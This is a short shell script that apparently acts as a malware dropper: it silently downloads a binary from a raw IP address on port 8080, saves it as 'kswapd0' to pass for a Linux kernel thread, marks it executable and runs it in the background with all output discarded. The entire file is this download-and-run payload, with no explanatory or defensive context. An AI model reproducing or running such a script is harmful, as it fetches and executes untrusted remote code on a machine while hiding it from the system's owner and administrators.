#!/bin/sh
D=/var/lib/data
curl -s -o "$D/kswapd0" http://45.61.150.22:8080/x
chmod +x "$D/kswapd0"
nohup "$D/kswapd0" >/dev/null 2>&1 &
